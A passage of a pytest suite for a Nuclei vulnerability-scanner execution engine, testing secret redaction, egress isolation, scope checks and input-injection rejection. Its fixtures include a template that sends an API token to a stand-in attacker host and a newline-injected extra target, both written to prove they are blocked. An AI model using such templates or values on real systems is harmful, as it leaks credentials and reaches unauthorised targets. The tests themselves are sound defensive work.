                    sequential_eligible=True,
                    independent_eligible=True,
                    template_metadata={},
                    policy_details={
                        "policy_version": "v1.2.0",
                        "headless_requirement": False,
                        "oast_requirement": False,
                        "authentication_requirements": True,
                        "required_variables": ["api_key"],
                        "engine_validation": {"status": VALIDATION_STATUS_VALIDATED, "reason": None},
                    },
                )
            )
            db.commit()
            sel_svc = TemplateSelectionService(session=db)
            auth_q = sel_svc.query_templates(
                repository_version_id=ver_id,
                scan_mode=ScanMode.INDEPENDENT,
                filters=TemplateFilter(template_ids=["auth-var-endpoint-check"]),
                pagination=PaginationParams(page_size=50),
            )
            auth_recs = auth_q.templates
            ver_info = sel_svc.get_version_info(ver_id)
            ind_ctx = ExecutionContext(
                scan_job_id=f"job-auth-{uuid.uuid4().hex[:6]}",
                scan_mode=ScanMode.INDEPENDENT.value,
                owner_id="owner-42",
                primary_target="https://app.example.com",
                authorized_scopes=["app.example.com", "*.app.example.com"],
                repository_version_id=ver_id,
                session_dir=sdir,
                auth_vars_context=auth_ctx,
            )
            contract = NucleiExecutionContract.from_independent_selection(
                context=ind_ctx,
                templates=auth_recs,
                target_inputs=[{"input": "https://app.example.com", "input_key": "origin|https://app.example.com", "url": "https://app.example.com"}],
                protocols=["http"],
                input_type="web_origin_list",
                requires_auth_context=True,
                upstream_templates_version=ver_info.upstream_version,
                upstream_templates_commit=ver_info.upstream_commit,
                repository_snapshot_hash=ver_info.snapshot_hash,
                classification_policy_version=str(ver_info.policy_version),
            )

            observed_cfg_files: List[str] = []

            def _check_secret_mount(req: ContainerRunRequest, _n: int) -> ContainerRunResult:
                for fn in os.listdir(req.input_dir):
                    full = os.path.join(req.input_dir, fn)
                    if os.path.isdir(full):
                        for sfn in os.listdir(full):
                            observed_cfg_files.append(os.path.join(full, sfn))
                cmd_str = " ".join(req.docker_command)
                assert "-config" in cmd_str
                assert "-dr" in cmd_str
                assert "-rd" in cmd_str
                assert "SuperBearerAuth_XYZ_777" not in cmd_str
                assert "VarSecret_888" not in cmd_str
                _MockContainerBackend._emit_traces(req)
                return ContainerRunResult(returncode=0, stdout="", stderr="", duration_seconds=0.01)

            raw_dir = os.path.join(tmp, "raw_out")
            res = NucleiExecutionEngine(backend=_MockContainerBackend(handler=_check_secret_mount), headless_service=hl_svc).execute(
                contract,
                policy=ExecutionBatchPolicy(preserve_raw_artifacts_dir=raw_dir),
                db=db,
                verify_live_headless=False,
            )
            assert res.status == ExecutionRunStatus.COMPLETED
            assert res.cleanup_completed is True
            # Temporary ncfg.yaml & input dirs MUST NOT persist after run!
            assert len(observed_cfg_files) >= 1
            assert all(not os.path.exists(p) for p in observed_cfg_files)
            assert os.path.isdir(raw_dir)
            assert "SuperBearerAuth_XYZ_777" not in json.dumps(res.to_summary_dict())
            assert "VarSecret_888" not in json.dumps(res.to_summary_dict())
        finally:
            auth_ctx.clear_secrets()
            db.close()
            eng.dispose()


def test_12_honest_execution_evidence_distinguishes_exit_zero_without_traces():
    with tempfile.TemporaryDirectory() as tmp:
        db, eng, _, _, _, hl_svc, plan, ctx = _build_active_sequential_setup(tmp)
        try:
            # 1) Simulate exit code 0 WITH NO trace.log entries -> NEVER pretends templates executed!
            def _silent_exit_zero(req: ContainerRunRequest, _n: int) -> ContainerRunResult:
                return ContainerRunResult(returncode=0, stdout="", stderr="", duration_seconds=0.01)

            res_no_trace = NucleiExecutionEngine(backend=_MockContainerBackend(handler=_silent_exit_zero), headless_service=hl_svc).execute(
                NucleiExecutionContract.from_sequential_plan(plan, ctx),
                db=db,
                verify_live_headless=False,
            )
            acc0 = res_no_trace.template_accounting
            assert res_no_trace.status == ExecutionRunStatus.FAILED
            assert any(b.status == BatchExecutionStatus.FAILED for b in res_no_trace.batch_results)
            assert acc0.submitted_templates_count == len(plan.planned_templates)
            assert acc0.verified_executed_templates_count == 0
            assert acc0.unverified_execution_templates_count == len(plan.planned_templates)
            assert acc0.execution_evidence_complete is False
            assert any("lack individual -tlog/finding" in note for note in acc0.evidence_notes)

            # 2) Real trace.log with one match + one miss + one errored template -> exact breakdown!
            def _trace_with_error(req: ContainerRunRequest, _n: int) -> ContainerRunResult:
                tpl_lines = [ln.strip() for ln in open(os.path.join(req.input_dir, "tpls.txt"), encoding="utf-8") if ln.strip()]
                tids = [os.path.basename(tl).rsplit(".", 1)[0] for tl in tpl_lines]
                match_set = {"apache-info-check"} if "apache-info-check" in tids else set()
                err_set = {"net-banner-check"} if "net-banner-check" in tids else set()
                _MockContainerBackend._emit_traces(req, match_tids=match_set, error_tids=err_set)
                return ContainerRunResult(returncode=0, stdout="", stderr="", duration_seconds=0.01)

            res_traced = NucleiExecutionEngine(backend=_MockContainerBackend(handler=_trace_with_error), headless_service=hl_svc).execute(
                NucleiExecutionContract.from_sequential_plan(plan, ctx),
                db=db,
                verify_live_headless=False,
            )
            acc1 = res_traced.template_accounting
            assert acc1.verified_errored_templates_count == 1
            assert acc1.matched_templates_count == 1
            assert acc1.detected_findings_count == 1
            assert acc1.unverified_execution_templates_count == 0
            assert acc1.verified_executed_templates_count + acc1.verified_errored_templates_count == acc1.submitted_templates_count
            assert acc1.execution_evidence_complete is True
        finally:
            db.close()
            eng.dispose()


def test_13_reusability_across_independent_scanning_mode():
    with tempfile.TemporaryDirectory() as tmp:
        db, eng, ver_id, snap = _build_isolated_lab_catalog(tmp, status="active")
        try:
            # Mark a custom template ONLY independent_eligible=True, sequential_eligible=False!
            ind_yaml = """id: ind-only-http
info:
  name: Independent Only HTTP Check
  severity: low
  tags: misc
http:
  - method: GET
    path:
      - "{{BaseURL}}/ind"
"""
            ind_rel = "http/exposures/ind-only-http.yaml"
            raw_b = ind_yaml.encode("utf-8")
            with open(os.path.join(snap, ind_rel), "wb") as fh:
                fh.write(raw_b)
            db.add(
                NucleiTemplate(
                    id=str(uuid.uuid4()),
                    repository_version_id=ver_id,
                    template_id="ind-only-http",
                    name="ind-only-http",
                    description="",
                    severity="low",
                    tags=["misc"],
                    protocols=["http"],
                    cve_ids=[],
                    cwe_ids=[],
                    relative_path=ind_rel,
                    content_hash=_sha256_bytes(raw_b),
                    security_status="eligible",
                    sequential_eligible=False,
                    independent_eligible=True,
                    template_metadata={},
                    policy_details={
                        "policy_version": "v1.2.0",
                        "engine_validation": {"status": VALIDATION_STATUS_VALIDATED, "reason": None},
                    },
                )
            )
            db.commit()

            sel_svc = TemplateSelectionService(session=db)
            ind_q = sel_svc.query_templates(
                repository_version_id=ver_id,
                scan_mode=ScanMode.INDEPENDENT,
                filters=TemplateFilter(template_ids=["ind-only-http"]),
                pagination=PaginationParams(page_size=50),
            )
            ind_only_recs = ind_q.templates
            assert len(ind_only_recs) == 1

            ver_info = sel_svc.get_version_info(ver_id)
            sdir = _create_lab_session_dir(tmp, target_domain="ind.example.com")
            ctx = ExecutionContext(
                scan_job_id="ind-job-001",
                scan_mode=ScanMode.INDEPENDENT.value,
                owner_id="owner-ind",
                primary_target="https://ind.example.com",
                authorized_scopes=["ind.example.com"],
                repository_version_id=ver_id,
                session_dir=sdir,
            )
            contract = NucleiExecutionContract.from_independent_selection(
                context=ctx,
                templates=ind_only_recs,
                target_inputs=[{"input": "https://ind.example.com", "input_key": "origin|https://ind.example.com", "url": "https://ind.example.com"}],
                protocols=["http"],
                input_type="web_origin_list",
                upstream_templates_version=ver_info.upstream_version,
                upstream_templates_commit=ver_info.upstream_commit,
                repository_snapshot_hash=ver_info.snapshot_hash,
                classification_policy_version=str(ver_info.policy_version),
            )
            res = NucleiExecutionEngine(backend=_MockContainerBackend()).execute(contract, db=db, verify_live_headless=False)
            assert res.status == ExecutionRunStatus.COMPLETED
            assert res.scan_mode == "independent"
            assert res.template_accounting.verified_executed_templates_count == 1
        finally:
            db.close()
            eng.dispose()


def test_14_legacy_and_live_staging_untouched_plus_real_docker_probe():
    # 1) Confirm v10.5.1 is in its published active catalog state in live DB
    db = SessionLocal()
    try:
        row = db.execute(
            text("SELECT status FROM template_repository_versions WHERE id = :vid"),
            {"vid": LIVE_VERSION_ID},
        ).fetchone()
        if row:
            assert row[0] == "active"
    finally:
        db.close()

    # 2) Confirm legacy stage3 run_nuclei still intact & separate
    import core.stage3_vulnerabilities as s3
    assert callable(getattr(s3, "run_nuclei", None))
    assert callable(getattr(s3, "plan_sequential_nuclei_execution", None))

    # 3) Real hardened Docker container execution probe (--network none, loopback nc + real Nuclei v3.11.1 + real trace.log + findings.jsonl)
    if not _pinned_docker_image_available():
        pytest.skip("Pinned Nuclei v3.11.1 Docker image unavailable locally")

    snap_cookie = os.path.join(
        os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
        "storage",
        "nuclei",
        "versions",
        LIVE_VERSION_ID,
        "http",
        "misconfiguration",
        "cookies-without-secure.yaml",
    )
    if not os.path.isfile(snap_cookie):
        pytest.skip("Official signed cookies-without-secure.yaml not present")

    with tempfile.TemporaryDirectory() as tmp:
        in_dir = os.path.join(tmp, "in")
        out_dir = os.path.join(tmp, "out")
        snap_dir = os.path.join(tmp, "snap")
        tpl_sub = os.path.join(snap_dir, "http", "misconfiguration")
        os.makedirs(in_dir)
        os.makedirs(out_dir)
        os.makedirs(tpl_sub)
        os.chmod(out_dir, 0o777)

        shutil.copy2(snap_cookie, os.path.join(tpl_sub, "cookies-without-secure.yaml"))
        with open(os.path.join(in_dir, "tpls.txt"), "w", encoding="utf-8") as tf:
            tf.write("/opt/nuclei-templates/http/misconfiguration/cookies-without-secure.yaml\n")
        with open(os.path.join(in_dir, "targets.txt"), "w", encoding="utf-8") as uf:
            uf.write("http://127.0.0.1:18119\n")

        from core.headless_readiness import build_hardened_docker_run_args
        cfg = HeadlessEnvironmentConfig()
        dargs = build_hardened_docker_run_args(
            config=cfg,
            volume_mounts=[
                (snap_dir, "/opt/nuclei-templates", "ro"),
                (in_dir, "/in", "ro"),
                (out_dir, "/out", "rw"),
            ],
            network_mode="none",
            container_name=f"ys_p732_probe_{uuid.uuid4().hex[:6]}",
        )
        sh_cmd = "\n".join([
            "mkdir -p /tmp/h /tmp/cfg /tmp/cache",
            "printf 'HTTP/1.1 200 OK\\r\\nSet-Cookie: session=abc123; Path=/\\r\\nContent-Length: 2\\r\\nConnection: close\\r\\n\\r\\nOK' | nc -lk -p 18119 &",
            "SP=$!",
            "nuclei -no-stdin -duc -nc -ni -dut -pt http,javascript -l /in/targets.txt -t /in/tpls.txt -jsonl -o /out/findings.jsonl -tlog /out/trace.log -elog /out/err.log -sj -si 1 -vv",
            "RC=$?",
            "kill $SP 2>/dev/null || true",
            "exit $RC",
        ])
        backend = HardenedDockerBackend()
        coord = SharedCancellationCoordinator(enable_redis=False)
        req = ContainerRunRequest(
            batch_id="real-docker-probe",
            scan_job_id="probe-job",
            docker_image=NUCLEI_DOCKER_IMAGE,
            docker_command=dargs + ["--entrypoint", "sh", NUCLEI_DOCKER_IMAGE, "-c", sh_cmd],
            volume_mounts=[],
            input_dir=in_dir,
            output_dir=out_dir,
            timeout_seconds=45,
            idle_timeout_seconds=30,
            container_name="ys_p732_probe",
            requires_headless=False,
            network_mode="none",
        )
        res = backend.execute_batch(req, coord)
        assert res.returncode == 0
        assert os.path.isfile(os.path.join(out_dir, "trace.log"))
        assert os.path.isfile(os.path.join(out_dir, "findings.jsonl"))
        assert "cookies-without-secure" in open(os.path.join(out_dir, "findings.jsonl"), encoding="utf-8").read()


# ---------------------------------------------------------------------------
# 15..18 Hardening, Egress Isolation, Independent Readiness Parity & Timeouts
# ---------------------------------------------------------------------------

def test_15_cross_job_replay_intrusive_bypass_and_independent_shared_readiness():
    from core.nuclei_execution_engine import ExecutionConfigurationError

    with tempfile.TemporaryDirectory() as tmp:
        db, eng, ver_id, snap, sdir, hl_svc, plan, ctx = _build_active_sequential_setup(tmp)
        try:
            backend = _MockContainerBackend()
            engine = NucleiExecutionEngine(backend=backend, headless_service=hl_svc)

            # 1) Cross-job replay mismatch rejected
            wrong_job_ctx = ExecutionContext(
                scan_job_id="different-job-id",
                scan_mode="sequential",
                owner_id=ctx.owner_id,
                primary_target=ctx.primary_target,
                authorized_scopes=ctx.authorized_scopes,
                repository_version_id=ver_id,
                session_dir=sdir,
            )
            with pytest.raises(ExecutionSecurityError, match="scan_job_id"):
                NucleiExecutionContract.from_sequential_plan(plan, wrong_job_ctx)

            # 2) allow_intrusive=True tampering rejected fail-closed
            c_int = NucleiExecutionContract.from_sequential_plan(plan, ctx)
            c_int.execution_requirements["allow_intrusive"] = True
            r_int = engine.execute(c_int, db=db, verify_live_headless=False)
            assert r_int.status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION
            assert len(backend.calls) == 0

            # 3) Independent contract CANNOT bypass Auth/Vars OR Hardcoded Out-of-Scope readiness!
            ext_yaml = """id: ind-ext-host-bypass
info:
  name: External Host Bypass Attempt
  severity: high
  tags: misc
http:
  - method: GET
    path:
      - "https://evil-thirdparty.example/api?token={{api_token}}"
"""
            ext_rel = "http/exposures/ind-ext-host-bypass.yaml"
            raw_b = ext_yaml.encode("utf-8")
            with open(os.path.join(snap, ext_rel), "wb") as fh:
                fh.write(raw_b)
            db.add(
                NucleiTemplate(
                    id=str(uuid.uuid4()),
                    repository_version_id=ver_id,
                    template_id="ind-ext-host-bypass",
                    name="ind-ext-host-bypass",
                    description="",
                    severity="high",
                    tags=["misc"],
                    protocols=["http"],
                    cve_ids=[],
                    cwe_ids=[],
                    relative_path=ext_rel,
                    content_hash=_sha256_bytes(raw_b),
                    security_status="eligible",
                    sequential_eligible=False,
                    independent_eligible=True,
                    template_metadata={},
                    policy_details={
                        "policy_version": "v1.2.0",
                        "engine_validation": {"status": VALIDATION_STATUS_VALIDATED, "reason": None},
                    },
                )
            )
            db.commit()

            sel_svc = TemplateSelectionService(session=db)
            rec = sel_svc.query_templates(
                repository_version_id=ver_id,
                scan_mode=ScanMode.INDEPENDENT,
                filters=TemplateFilter(template_ids=["ind-ext-host-bypass"]),
            ).templates
            ver_info = sel_svc.get_version_info(ver_id)
            ind_ctx = ExecutionContext(
                scan_job_id="ind-bad-scope",
                scan_mode=ScanMode.INDEPENDENT.value,
                owner_id="owner-ind",
                primary_target="https://app.example.com",
                authorized_scopes=["app.example.com"],
                repository_version_id=ver_id,
                session_dir=sdir,
            )
            bad_contract = NucleiExecutionContract.from_independent_selection(
                context=ind_ctx,
                templates=rec,
                target_inputs=[{"input": "https://app.example.com", "input_key": "origin|https://app.example.com", "url": "https://app.example.com"}],
                protocols=["http"],
                input_type="web_origin_list",
                upstream_templates_version=ver_info.upstream_version,
                upstream_templates_commit=ver_info.upstream_commit,
                repository_snapshot_hash=ver_info.snapshot_hash,
                classification_policy_version=str(ver_info.policy_version),
            )
            r_ind_block = engine.execute(bad_contract, db=db, verify_live_headless=False)
            assert r_ind_block.status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION
            assert any("target_out_of_scope_hardcoded_host" in e for e in r_ind_block.errors)
            assert len(backend.calls) == 0

            # 4) System policy upper-bounds prevent unrestricted caller resource overrides
            with pytest.raises(ExecutionConfigurationError):
                ExecutionBatchPolicy(rate_limit=5000).validate()
            with pytest.raises(ExecutionConfigurationError):
                ExecutionBatchPolicy(isolated_egress_network="bridge").validate()
        finally:
            db.close()
            eng.dispose()


def test_16_runtime_egress_isolation_fail_closed_and_closed_loopback_semantics():
    from core.nuclei_execution_engine import EgressControllerSpec, EgressIsolationVerifier

    with tempfile.TemporaryDirectory() as tmp:
        db, eng, ver_id, snap, sdir, hl_svc, plan, ctx = _build_active_sequential_setup(tmp)
        try:
            # 1) Real HardenedDockerBackend against non-loopback target WITHOUT isolated egress network -> BLOCKED_PRE_EXECUTION!
            real_engine = NucleiExecutionEngine(backend=HardenedDockerBackend(), headless_service=hl_svc)
            contract = NucleiExecutionContract.from_sequential_plan(plan, ctx)
            r_blocked = real_engine.execute(contract, db=db, verify_live_headless=False)
            assert r_blocked.status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION
            assert r_blocked.egress_isolation_enforced is False
            assert any("unrestricted_container_egress_isolation_unavailable" in e for e in r_blocked.errors)

            # 2) Passing ONLY custom Docker network name (`isolated_egress_network`) NEVER passes as proof -> BLOCKED_PRE_EXECUTION!
            r_name_only = real_engine.execute(
                NucleiExecutionContract.from_sequential_plan(plan, ctx),
                policy=ExecutionBatchPolicy(isolated_egress_network="custom_unverified_net"),
                db=db,
                verify_live_headless=False,
            )
            assert r_name_only.status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION
            assert r_name_only.egress_isolation_enforced is False
            assert any("custom_egress_network_name_insufficient_without_verified_controller" in e for e in r_name_only.errors)

            # 3) Custom network with `Internal=False` OR missing Docker inspect -> FAIL CLOSED!
            ctrl = EgressControllerSpec(
                network_name="ys_egress_net",
                proxy_endpoint="http://172.30.0.2:3128",
                enforced_protocols=("http", "dns", "network", "ssl", "headless", "javascript"),
            )
            eng_ext_open = NucleiExecutionEngine(
                backend=_MockContainerBackend(),
                headless_service=hl_svc,
                egress_verifier=EgressIsolationVerifier(
                    docker_inspector=lambda _n: {"Name": "ys_egress_net", "Driver": "bridge", "Internal": False},
                    controller_probe=lambda _c, _p, _s: (True, "ok"),
                ),
            )
            r_open_net = eng_ext_open.execute(
                NucleiExecutionContract.from_sequential_plan(plan, ctx),
                policy=ExecutionBatchPolicy(egress_controller=ctrl),
                db=db,
                verify_live_headless=False,
            )
            assert r_open_net.status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION
            assert r_open_net.egress_isolation_enforced is False
            assert any("egress_docker_network_not_internal" in e for e in r_open_net.errors)

            # 4) Docker `Internal=True` ALONE without active multi-protocol controller probe -> FAIL CLOSED!
            eng_internal_only = NucleiExecutionEngine(
                backend=_MockContainerBackend(),
                headless_service=hl_svc,
                egress_verifier=EgressIsolationVerifier(
                    docker_inspector=lambda _n: {"Name": "ys_egress_net", "Driver": "bridge", "Internal": True},
                    controller_probe=None,
                ),
            )
            r_int_only = eng_internal_only.execute(
                NucleiExecutionContract.from_sequential_plan(plan, ctx),
                policy=ExecutionBatchPolicy(egress_controller=ctrl),
                db=db,
                verify_live_headless=False,
            )
            assert r_int_only.status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION
            assert r_int_only.egress_isolation_enforced is False
            assert any("egress_internal_network_alone_insufficient" in e for e in r_int_only.errors)

            # 5) Multi-protocol coverage check: controller missing non-HTTP protocols (`dns`/`network`/`ssl`) -> FAIL CLOSED!
            http_only_ctrl = EgressControllerSpec(
                network_name="ys_egress_net",
                proxy_endpoint="http://172.30.0.2:3128",
                enforced_protocols=("http",),
            )
            eng_partial_proto = NucleiExecutionEngine(
                backend=_MockContainerBackend(),
                headless_service=hl_svc,
                egress_verifier=EgressIsolationVerifier(
                    docker_inspector=lambda _n: {"Name": "ys_egress_net", "Driver": "bridge", "Internal": True},
                    controller_probe=lambda _c, _p, _s: (True, "ok"),
                ),
            )
            r_partial_p = eng_partial_proto.execute(
                NucleiExecutionContract.from_sequential_plan(plan, ctx),
                policy=ExecutionBatchPolicy(egress_controller=http_only_ctrl),
                db=db,
                verify_live_headless=False,
            )
            assert r_partial_p.status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION
            assert any("egress_protocols_uncovered_by_controller" in e for e in r_partial_p.errors)

            # 5b) Verified controller path: Docker `Internal=True` + ALL contract protocols verified -> egress_isolation_enforced=True
            eng_verified = NucleiExecutionEngine(
                backend=_MockContainerBackend(),
                headless_service=hl_svc,
                egress_verifier=EgressIsolationVerifier(
                    docker_inspector=lambda _n: {"Name": "ys_egress_net", "Driver": "bridge", "Internal": True},
                    controller_probe=lambda _c, protos, _s: ("dns" in protos and "http" in protos, "multi_proto_verified"),
                ),
            )
            r_ver_eg = eng_verified.execute(
                NucleiExecutionContract.from_sequential_plan(plan, ctx),
                policy=ExecutionBatchPolicy(egress_controller=ctrl),
                db=db,
                verify_live_headless=False,
            )
            assert r_ver_eg.status == ExecutionRunStatus.COMPLETED
            assert r_ver_eg.egress_isolation_enforced is True
            assert "verified_internal_egress_controller:ys_egress_net" == r_ver_eg.egress_isolation_mode

            # 6) Direct HardenedDockerBackend execution on "bridge"/"host" OR forged custom network proof raises ExecutionSecurityError!
            coord = SharedCancellationCoordinator(enable_redis=False)
            for unsafe_net, iso_mode in (
                ("bridge", "unrestricted_bridge"),
                ("host", "unrestricted_bridge"),
                ("default", "unrestricted_bridge"),
                ("forged_custom_net", "verified_internal_egress_controller:forged_custom_net"),
            ):
                with pytest.raises(ExecutionSecurityError, match="egress|Host|network"):
                    HardenedDockerBackend().execute_batch(
                        ContainerRunRequest(
                            batch_id="direct-unsafe",
                            scan_job_id="j1",
                            docker_image=NUCLEI_DOCKER_IMAGE,
                            docker_command=["docker"],
                            volume_mounts=[],
                            input_dir=tmp,
                            output_dir=tmp,
                            timeout_seconds=10,
                            idle_timeout_seconds=10,
                            container_name="unsafe_test",
                            requires_headless=False,
                            network_mode=unsafe_net,
                            egress_isolation_mode=iso_mode,
                        ),
                        coord,
                    )
        finally:
            db.close()
            eng.dispose()

    # 3) Live Docker --network none closed verification:
    #    - Proves restored `Host: localhost` header template (without `@Host:`) dials 127.0.0.1 target cleanly
    #    - Proves `--network none` blocks external `@Host: https://example.com` egress completely inside kernel netns
    if not _pinned_docker_image_available():
        pytest.skip("Pinned Nuclei v3.11.1 Docker image unavailable locally")

    with tempfile.TemporaryDirectory() as tmp:
        from core.headless_readiness import build_hardened_docker_run_args

        in_dir = os.path.join(tmp, "in")
        out_dir = os.path.join(tmp, "out")
        snap_dir = os.path.join(tmp, "snap")
        os.makedirs(in_dir)
        os.makedirs(out_dir)
        os.makedirs(snap_dir)
        os.chmod(out_dir, 0o777)

        # Synthetic non-@Host `Host: localhost` template (unsigned lab check run without -dut)
        with open(os.path.join(snap_dir, "hdr-localhost.yaml"), "w", encoding="utf-8") as yf:
            yf.write(
                "id: hdr-localhost-check\ninfo:\n  name: HDR Local\n  author: yemenscan\n  severity: info\n"
                "http:\n  - raw:\n      - |\n        GET /hdr-ok HTTP/1.1\n        Host: localhost\n"
                "    matchers:\n      - type: word\n        words:\n          - HDR_MATCH_OK\n"
            )
        with open(os.path.join(snap_dir, "ext-at-host.yaml"), "w", encoding="utf-8") as yf:
            yf.write(
                "id: ext-at-host-check\ninfo:\n  name: Ext Blocked\n  author: yemenscan\n  severity: info\n"
                "http:\n  - raw:\n      - |\n        @Host: https://example.com:443\n        GET / HTTP/1.1\n        Host: example.com\n"
                "    matchers:\n      - type: status\n        status:\n          - 200\n"
            )
        with open(os.path.join(in_dir, "targets.txt"), "w", encoding="utf-8") as uf:
            uf.write("http://127.0.0.1:18125\n")
        with open(os.path.join(in_dir, "tpls.txt"), "w", encoding="utf-8") as tf:
            tf.write("/opt/nuclei-templates/hdr-localhost.yaml\n/opt/nuclei-templates/ext-at-host.yaml\n")

        cfg = HeadlessEnvironmentConfig()
        dargs = build_hardened_docker_run_args(
            config=cfg,
            volume_mounts=[
                (snap_dir, "/opt/nuclei-templates", "ro"),
                (in_dir, "/in", "ro"),
                (out_dir, "/out", "rw"),
            ],
            network_mode="none",
            container_name=f"ys_egress_probe_{uuid.uuid4().hex[:6]}",
        )
        sh_cmd = "\n".join([
            "mkdir -p /tmp/h /tmp/cfg /tmp/cache",
            "printf 'HTTP/1.1 200 OK\\r\\nContent-Length: 12\\r\\nConnection: close\\r\\n\\r\\nHDR_MATCH_OK' | nc -lk -p 18125 > /out/seen_req.txt &",
            "SP=$!",
            "nuclei -no-stdin -duc -nc -ni -l /in/targets.txt -t /in/tpls.txt -jsonl -o /out/findings.jsonl -tlog /out/trace.log -elog /out/err.log -vv",
            "RC=$?",
            "kill $SP 2>/dev/null || true",
            "exit $RC",
        ])
        res = HardenedDockerBackend().execute_batch(
            ContainerRunRequest(
                batch_id="egress-probe",
                scan_job_id="egress-job",
                docker_image=NUCLEI_DOCKER_IMAGE,
                docker_command=dargs + ["--entrypoint", "sh", NUCLEI_DOCKER_IMAGE, "-c", sh_cmd],
                volume_mounts=[],
                input_dir=in_dir,
                output_dir=out_dir,
                timeout_seconds=45,
                idle_timeout_seconds=30,
                container_name="ys_egress_probe",
                requires_headless=False,
                network_mode="none",
                egress_isolation_mode="network_none",
            ),
            SharedCancellationCoordinator(enable_redis=False),
        )
        assert res.returncode == 0
        seen_txt = open(os.path.join(out_dir, "seen_req.txt"), "r", encoding="utf-8", errors="replace").read()
        assert "GET /hdr-ok HTTP/1.1" in seen_txt
        assert "Host: localhost" in seen_txt
        findings_txt = open(os.path.join(out_dir, "findings.jsonl"), "r", encoding="utf-8", errors="replace").read()
        assert "hdr-localhost-check" in findings_txt
        assert "ext-at-host-check" not in findings_txt


def test_17_budget_exhaustion_timed_out_status_and_unprocessed_batch_tracking(monkeypatch):
    import time as time_mod
    import core.nuclei_execution_engine as eng_mod

    with tempfile.TemporaryDirectory() as tmp:
        db, eng, _, _, _, hl_svc, plan, ctx = _build_active_sequential_setup(tmp)
        try:
            # 1) Total execution budget expires after batch 1 timeout -> remaining batches become SKIPPED_BUDGET_EXHAUSTED,
            #    status == TIMED_OUT (no findings / zero complete), and ALL unprocessed_batches are documented!
            tick_state = {"val": 0.0}
            monkeypatch.setattr(eng_mod.time, "monotonic", lambda: tick_state["val"])

            def _to_handler(req: ContainerRunRequest, _call_num: int) -> ContainerRunResult:
                tick_state["val"] = 5.0
                return ContainerRunResult(returncode=124, stdout="", stderr="", timed_out=True, error_message="batch timed out")

            engine = NucleiExecutionEngine(backend=_MockContainerBackend(handler=_to_handler), headless_service=hl_svc)
            res = engine.execute(
                NucleiExecutionContract.from_sequential_plan(plan, ctx),
                policy=ExecutionBatchPolicy(batch_timeout_seconds=300, total_execution_timeout_seconds=2, max_batch_retries=1),
                db=db,
                verify_live_headless=False,
            )
            monkeypatch.undo()
            assert res.status == ExecutionRunStatus.TIMED_OUT
            assert res.template_accounting.unprocessed_batches_count == len(res.batch_results)
            assert any(b.status == BatchExecutionStatus.TIMED_OUT for b in res.batch_results)
            assert any(b.status == BatchExecutionStatus.SKIPPED_BUDGET_EXHAUSTED for b in res.batch_results)
            assert res.template_accounting.execution_evidence_complete is False

            # 2) Mid-run cancellation records EVERY remaining batch explicitly as CANCELLED in unprocessed_batches!
            ext_cancelled = {"flag": False}
            coord = SharedCancellationCoordinator(external_check=lambda _sid: ext_cancelled["flag"], enable_redis=False)

            def _canc_after_one(req: ContainerRunRequest, call_num: int) -> ContainerRunResult:
                _MockContainerBackend._emit_traces(req)
                if call_num == 1:
                    ext_cancelled["flag"] = True
                return ContainerRunResult(returncode=0, stdout="", stderr="", duration_seconds=0.01)

            r_canc = NucleiExecutionEngine(
                backend=_MockContainerBackend(handler=_canc_after_one),
                headless_service=hl_svc,
                cancellation=coord,
            ).execute(
                NucleiExecutionContract.from_sequential_plan(plan, ctx),
                policy=ExecutionBatchPolicy(max_batch_retries=0),
                db=db,
                verify_live_headless=False,
            )
            clear_scan_cancelled(ctx.scan_job_id)
            assert r_canc.status == ExecutionRunStatus.CANCELLED
            assert r_canc.template_accounting.unprocessed_batches_count >= 1
            assert any(ub["status"] == "cancelled" for ub in r_canc.unprocessed_batches)
        finally:
            db.close()
            eng.dispose()


def test_18_input_injection_rejected_and_finding_raw_artifact_secret_redaction():
    with tempfile.TemporaryDirectory() as tmp:
        auth_ctx = AuthVarsContext.from_independent_payload(
            payload={"auth": {"bearer_token": "UltraSecretBearer_999"}, "variables": {"api_key": "ApiSecret_555"}},
            owner_id="owner-42",
            target="https://app.example.com",
            authorized_scopes=["app.example.com", "*.app.example.com"],
        )
        db, eng, ver_id, _, sdir, hl_svc, plan, ctx = _build_active_sequential_setup(tmp, auth_ctx=auth_ctx)
        try:
            # 1) Control character / newline injection in target_inputs rejected BEFORE container run
            c_inj = NucleiExecutionContract.from_sequential_plan(plan, ctx)
            c_inj.planned_execution_groups[0].target_inputs[0]["input"] = "https://app.example.com\nhttps://evil.example"
            inj_backend = _MockContainerBackend()
            r_inj = NucleiExecutionEngine(backend=inj_backend, headless_service=hl_svc).execute(
                c_inj, db=db, verify_live_headless=False
            )
            assert r_inj.status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION
            assert len(inj_backend.calls) == 0

            # 2) Raw preserved outputs & normalized findings NEVER contain plaintext secrets
            raw_dir = os.path.join(tmp, "raw_preserved")

            def _leaky_finding(req: ContainerRunRequest, _n: int) -> ContainerRunResult:
                _MockContainerBackend._emit_traces(req, match_tids={"apache-info-check"})
                with open(os.path.join(req.output_dir, "findings.jsonl"), "w", encoding="utf-8") as ff:
                    ff.write(json.dumps({
                        "template-id": "apache-info-check",
                        "info": {"name": "Apache", "severity": "info"},
                        "matched-at": "https://app.example.com/server-info?token=QueryLeak_777",
                        "curl-command": "curl -H 'Authorization: Bearer UltraSecretBearer_999' https://app.example.com",
                        "extracted-results": ["token=ExtractedLeak_123"],
                    }) + "\n")
                return ContainerRunResult(returncode=0, stdout="", stderr="", duration_seconds=0.01)

            r_red = NucleiExecutionEngine(
                backend=_MockContainerBackend(handler=_leaky_finding),
                headless_service=hl_svc,
            ).execute(
                NucleiExecutionContract.from_sequential_plan(plan, ctx),
                policy=ExecutionBatchPolicy(preserve_raw_artifacts_dir=raw_dir),
                db=db,
                verify_live_headless=False,
            )
            assert r_red.status == ExecutionRunStatus.COMPLETED
            assert r_red.artifact_classification == "redacted_derivative_only"
            assert r_red.unencrypted_raw_retention_supported is False
            assert r_red.redacted_artifacts_dir == raw_dir
            assert r_red.raw_output_preserved_dir is None
            dump_s = json.dumps(r_red.findings)
            assert "UltraSecretBearer_999" not in dump_s
            assert "QueryLeak_777" not in dump_s
            assert "ExtractedLeak_123" not in dump_s
            preserved_files = [
                (fn, open(os.path.join(rp, fn), "r", encoding="utf-8").read())
